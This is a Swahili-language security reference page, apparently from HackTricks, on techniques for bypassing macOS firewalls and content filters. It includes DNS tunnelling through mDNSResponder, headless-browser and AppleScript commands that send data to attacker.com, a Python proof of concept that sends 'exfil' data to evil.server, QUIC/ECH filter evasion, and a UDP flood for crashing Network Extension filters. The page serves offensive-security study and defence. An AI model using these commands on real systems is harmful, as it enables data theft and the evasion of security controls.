# <span class="translation-source-anchor" id="macos-bypassing-firewalls"></span>Kupita kwenye ngome za macOS

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="found-techniques"></span>Mbinu zilizopatikana

Mbinu zifuatazo zilionekana kufanya kazi katika baadhi ya programu za ngome za macOS.

### <span class="translation-source-anchor" id="abusing-whitelist-names"></span>Kutumia vibaya majina ya orodha zilizoidhinishwa

- Kwa mfano, kuita programu hasidi kwa majina ya michakato ya macOS inayojulikana, kama vile **`launchd`**

### <span class="translation-source-anchor" id="synthetic-click"></span>Kubofya kwa kuiga

- Ikiwa ngome itaomba mtumiaji ruhusa, ifanye programu hasidi **ibofye Ruhusu**

### <span class="translation-source-anchor" id="use-apple-signed-binaries"></span>**Tumia programu zinazotekelezeka zilizotiwa saini na Apple**

- Kama vile **`curl`**, na pia nyingine kama **`whois`**

### <span class="translation-source-anchor" id="well-known-apple-domains"></span>Vikoa vya Apple vinavyojulikana

Ngome inaweza kuruhusu miunganisho kwenye vikoa vya Apple vinavyojulikana kama vile **`apple.com`** au **`icloud.com`**. Na iCloud inaweza kutumiwa kama C2.

### <span class="translation-source-anchor" id="generic-bypass"></span>Njia za jumla za kupita kwenye ngome

Baadhi ya mawazo ya kujaribu ili kupita ngome

### <span class="translation-source-anchor" id="check-allowed-traffic"></span>Angalia trafiki inayoruhusiwa

Kujua trafiki inayoruhusiwa kutakusaidia kutambua vikoa vinavyoweza kuwa kwenye orodha iliyoidhinishwa au programu zinazoruhusiwa kuvifikia

```bash
lsof -i TCP -sTCP:ESTABLISHED
```

### <span class="translation-source-anchor" id="abusing-dns"></span>Kutumia vibaya DNS

Kwenye macOS, mchakato **hauwasiliani** moja kwa moja na seva ya DNS. Utafsiri wa majina hupitishwa kupitia **XPC** na **`mDNSResponder`** (`/usr/sbin/mDNSResponder`), daemon ya mfumo iliyotiwa saini na Apple. Kwa hiyo, kila ombi la kutafuta jina kwenye mashine hutoka kwenye kifaa kama trafiki **kutoka kwa `mDNSResponder`** , badala ya kutoka kwa mchakato ulioomba jina hilo. Kwa hiyo, ngome kwa kawaida huiamini daemon hiyo bila masharti—kuizuia kungevuruga utatuzi wa majina katika mfumo mzima.<sup>[[1]](#references)</sup>

Hivyo DNS inakuwa njia inayobaki wazi hata ngome inapozuia soketi za programu hasidi yenyewe:<sup>[[1]](#references)</sup>

1. Programu hasidi hujaribu kuunganisha kwenye `evil.com`. Muunganisho wake wa kutoka **wenyewe** hukaguliwa na ngome na **kuzuiwa**.
2. Badala yake, programu hasidi huiomba `mDNSResponder` **itafute anwani ya** `evil.com` kupitia XPC.
3. Ngome hukagua ombi linalotokana na hilo, humwona kitafutaji anwani kinachoaminika na kutiwa saini na Apple kuwa ndicho kilicholianzisha, kisha **hukurusu**.
4. Ombi hufika kwenye seva ya DNS—na ikiwa mshambuliaji anaendesha seva yenye mamlaka ya `evil.com`, anadhibiti ncha zote mbili za mawasiliano.

Kwa kuwa mshambulizi anamiliki eneo hilo, hakuna haja ya «muunganisho» wowote: data hufichwa ndani ya **lebo zilizoulizwa** (kwa mfano, `<encoded-chunk>.evil.com`) na amri hurudi ndani ya **rekodi za majibu** (TXT, A, CNAME…), ambayo ni mbinu ya kawaida ya kutunza mawasiliano fiche kupitia DNS kwa kutumia mchakato ulioidhinishwa kikamilifu.

Mchakato wowote usio na mapendeleo unaweza kuendesha daemon moja kwa moja, njia rahisi ya kuthibitisha kuwa njia iko wazi:

```bash
# resolution is performed by mDNSResponder on the caller's behalf
dns-sd -G v4v6 evil.com
```

### <span class="translation-source-anchor" id="via-browser-apps"></span>Kupitia programu za kivinjari

- **oascript**

```applescript
tell application "Safari"
    run
    tell application "Finder" to set visible of process "Safari" to false
    make new document
    set the URL of document 1 to "https://attacker.com?data=data%20to%20exfil
end tell
```

- Google Chrome

```bash
"Google Chrome" --crash-dumps-dir=/tmp --headless "https://attacker.com?data=data%20to%20exfil"
```

- Firefox

```bash
firefox-bin --headless "https://attacker.com?data=data%20to%20exfil"
```

- Safari

```bash
open -j -a Safari "https://attacker.com?data=data%20to%20exfil"
```

### <span class="translation-source-anchor" id="via-processes-injections"></span>Kupitia kudunga michakato

Ukiweza **kudunga msimbo kwenye mchakato** unaoruhusiwa kuunganishwa na seva yoyote, unaweza kukwepa ulinzi wa ngome:


{{#ref}}
macos-proces-abuse/
{{#endref}}

---

## <span class="translation-source-anchor" id="recent-macos-firewall-bypass-vulnerabilities-2023-2025"></span>Udhaifu wa hivi karibuni wa kukwepa ngome ya macOS (2023–2025)

### <span class="translation-source-anchor" id="web-content-filter-screen-time-bypass--cve-2024-44206"></span>Kukwepa kichujio cha maudhui ya wavuti (Screen Time) – **CVE-2024-44206**
Mnamo Julai 2024, Apple ilirekebisha hitilafu kubwa katika Safari/WebKit iliyovuruga “Kichujio cha maudhui ya wavuti” kinachotumika kote kwenye mfumo na vidhibiti vya wazazi vya Screen Time.
URI iliyoundwa mahsusi (kwa mfano, yenye “://” iliyosimbwa mara mbili kwa URL) haitambuliwi na ACL ya Screen Time lakini WebKit huikubali, kwa hiyo ombi hutumwa nje bila kuchujwa. Kwa hiyo, mchakato wowote unaoweza kufungua URL (ikiwemo msimbo uliofungiwa kwenye sandbox au ambao haujasainiwa) unaweza kufikia vikoa ambavyo mtumiaji au wasifu wa MDM amevizuia waziwazi.<sup>[[2]](#references)</sup>

Jaribio la vitendo (mfumo ambao haujapata kiraka):

```bash
open "http://attacker%2Ecom%2F./"   # should be blocked by Screen Time
# if the patch is missing Safari will happily load the page
```

### <span class="translation-source-anchor" id="packet-filter-pf-rule-ordering-bug-in-early-macos-14-sonoma"></span>Hitilafu ya mpangilio wa kanuni za Packet Filter (PF) katika matoleo ya awali ya macOS 14 “Sonoma”
Wakati wa mzunguko wa beta wa macOS 14, Apple ilianzisha hitilafu ya kurudi nyuma katika kifungashio cha userspace kinachozunguka **`pfctl`**.
Kanuni zilizoongezwa kwa neno kuu la `quick` (linalotumiwa na swichi nyingi za VPN za kukatisha muunganisho) zilipuuzwa kimyakimya, na kusababisha uvujaji wa trafiki hata pale kiolesura cha VPN/ngome kilipoonyesha *imezuiwa*. Hitilafu hiyo ilithibitishwa na watoa huduma kadhaa wa VPN na kurekebishwa katika RC 2 (build 23A344).<sup>[[6]](#references)</sup>

Ukaguzi wa haraka wa uvujaji:

```bash
pfctl -sr | grep quick       # rules are present…
sudo tcpdump -n -i en0 not port 53   # …but packets still leave the interface
```

### <span class="translation-source-anchor" id="abusing-apple-signed-helper-services-legacy--pre-macos-112"></span>Kutumia vibaya huduma saidizi zilizosainiwa na Apple (za zamani – kabla ya macOS 11.2)
Kabla ya macOS 11.2, **`ContentFilterExclusionList`** iliruhusu takriban programu-tarakilishi 50 za Apple kama vile **`nsurlsessiond`** na App Store kukwepa ngome zote za kichujio cha soketi zilizotekelezwa kwa mfumo wa Network Extension (LuLu, Little Snitch, n.k.).
Programu hasidi ingeweza tu kuanzisha mchakato uliotengwa—au kudunga msimbo ndani yake—kisha kuelekeza trafiki yake kupitia soketi ambayo tayari imeruhusiwa. Apple iliondoa kabisa orodha ya vizuizi katika macOS 11.2, lakini mbinu hii bado inahusika kwenye mifumo ambayo haiwezi kusasishwa.<sup>[[3]](#references)</sup>

Mfano wa uthibitisho wa dhana (kabla ya 11.2):

```python
import subprocess, socket
# Launch excluded App Store helper (path collapsed for clarity)
subprocess.Popen(['/System/Applications/App\\ Store.app/Contents/MacOS/App Store'])
# Connect through the inherited socket
s = socket.create_connection(("evil.server", 443))
s.send(b"exfil...")
```

### <span class="translation-source-anchor" id="quicech-to-evade-network-extension-domain-filters-macos-12"></span>QUIC/ECH kukwepa vichujio vya kikoa vya Network Extension (macOS 12+)
NEFilter Packet/Data Providers hutegemea SNI/ALPN ya TLS ClientHello. Kwa **HTTP/3 kupitia QUIC (UDP/443)** na **Encrypted Client Hello (ECH)** , SNI hubaki imesimbwa kwa njia fiche, NetExt haiwezi kuchanganua mtiririko, na kanuni za majina ya seva pangishi mara nyingi huruhusu muunganisho kwa chaguomsingi, hivyo programu hasidi inaweza kufikia vikoa vilivyozuiwa bila kugusa DNS.<sup>[[5]](#references)</sup>

PoC ndogo:

```bash
# Chrome/Edge – force HTTP/3 and ECH
/Applications/Google\ Chrome.app/Contents/MacOS/Google\ Chrome \
  --enable-quic --origin-to-force-quic-on=attacker.com:443 \
  --enable-features=EncryptedClientHello --user-data-dir=/tmp/h3test \
  https://attacker.com/payload

# cURL 8.10+ built with quiche
curl --http3-only https://attacker.com/payload
```

Ikiwa QUIC/ECH bado imewashwa, hii ni njia rahisi ya kukwepa kichujio cha majina ya seva pangishi.

### <span class="translation-source-anchor" id="macos-15-sequoia-network-extension-instability-20242025"></span>Kutokuwa thabiti kwa Network Extension kwenye macOS 15 “Sequoia” (2024–2025)
Matoleo ya awali ya 15.0/15.1 husababisha vichujio vya **Network Extension** vya wahusika wengine kuacha kufanya kazi (LuLu, Little Snitch, Defender, SentinelOne, n.k.). Kichujio kinapowashwa upya, macOS huondoa kanuni za mtiririko wake na bidhaa nyingi huruhusu muunganisho kwa chaguomsingi. Kujaza kichujio kwa maelfu ya mitiririko mifupi ya UDP (au kulazimisha QUIC/ECH) kunaweza kusababisha hitilafu hiyo kurudiwa na kuacha mwanya wa C2/uchujaji wa data, huku kiolesura cha GUI kikiendelea kudai kuwa ngome inafanya kazi.<sup>[[4]](#references)</sup>

Uzalishaji upya wa haraka (kifaa salama cha maabara):

```bash
# create many short UDP flows to exhaust NE filter queues
python3 - <<'PY'
import socket, os
for i in range(5000):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.sendto(b'X'*32, ('1.1.1.1', 53))
PY
# watch for NetExt crash / reconnect loop
log stream --predicate 'subsystem == "com.apple.networkextension"' --style syslog
```

---

## <span class="translation-source-anchor" id="tooling-tips-for-modern-macos"></span>Vidokezo vya zana kwa macOS za kisasa

1. Kagua kanuni za sasa za PF zinazozalishwa na ngome za GUI:
   ```bash
   sudo pfctl -a com.apple/250.ApplicationFirewall -sr
   ```
2. Orodhesha programu-tumizi ambazo tayari zina haki ya *outgoing-network* (inafaa kwa kutumia haki hizo):
   ```bash
   codesign -d --entitlements :- /path/to/bin 2>/dev/null \
       | plutil -extract com.apple.security.network.client xml1 -o - -
   ```
3. Sajili kichujio chako cha maudhui cha Network Extension kwa programu ukitumia Objective-C/Swift.  
   PoC ndogo isiyohitaji root, inayosambaza pakiti kwenye soketi ya ndani, inapatikana katika msimbo chanzo wa **LuLu** wa Patrick Wardle.

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [DEF CON 26 - Patrick Wardle - Fire & Ice: Kuunda na Kuvunja Ngome za macOS](https://www.youtube.com/watch?v=UlT5KFTMn2k)
- [2] [Kukwepa kichujio cha maudhui ya wavuti cha Apple huruhusu ufikiaji usio na vizuizi wa maudhui yaliyozuiwa (CVE-2024-44206) - Nosebeard Labs](https://nosebeard.co/advisories/nbl-001.html)
- [3] [Apple Yaondoa Kipengele cha macOS Kilichoruhusu Programu Kukwepa Usalama wa Ngome - The Hacker News](https://thehackernews.com/2021/01/apple-removes-macos-feature-that.html)
- [4] [Bidhaa za Usalama wa Mtandao Zashindwa Baada ya Sasisho la macOS Sequoia - SecurityWeek](https://www.securityweek.com/cybersecurity-products-conking-out-after-macos-sequoia-update/)
- [5] [Tumia ulinzi wa mtandao kusaidia kuzuia miunganisho ya macOS kwenye tovuti hasidi - Microsoft Defender for Endpoint | Microsoft Learn](https://learn.microsoft.com/en-us/defender-endpoint/network-protection-macos)
- [6] [Hitilafu ya ngome ya macOS 14 Sonoma imerekebishwa! - Blogu ya Mullvad VPN](https://mullvad.net/en/blog/2023/9/22/macos-14-sonoma-firewall-bug-fixed)

{{#include ../../banners/hacktricks-training.md}}
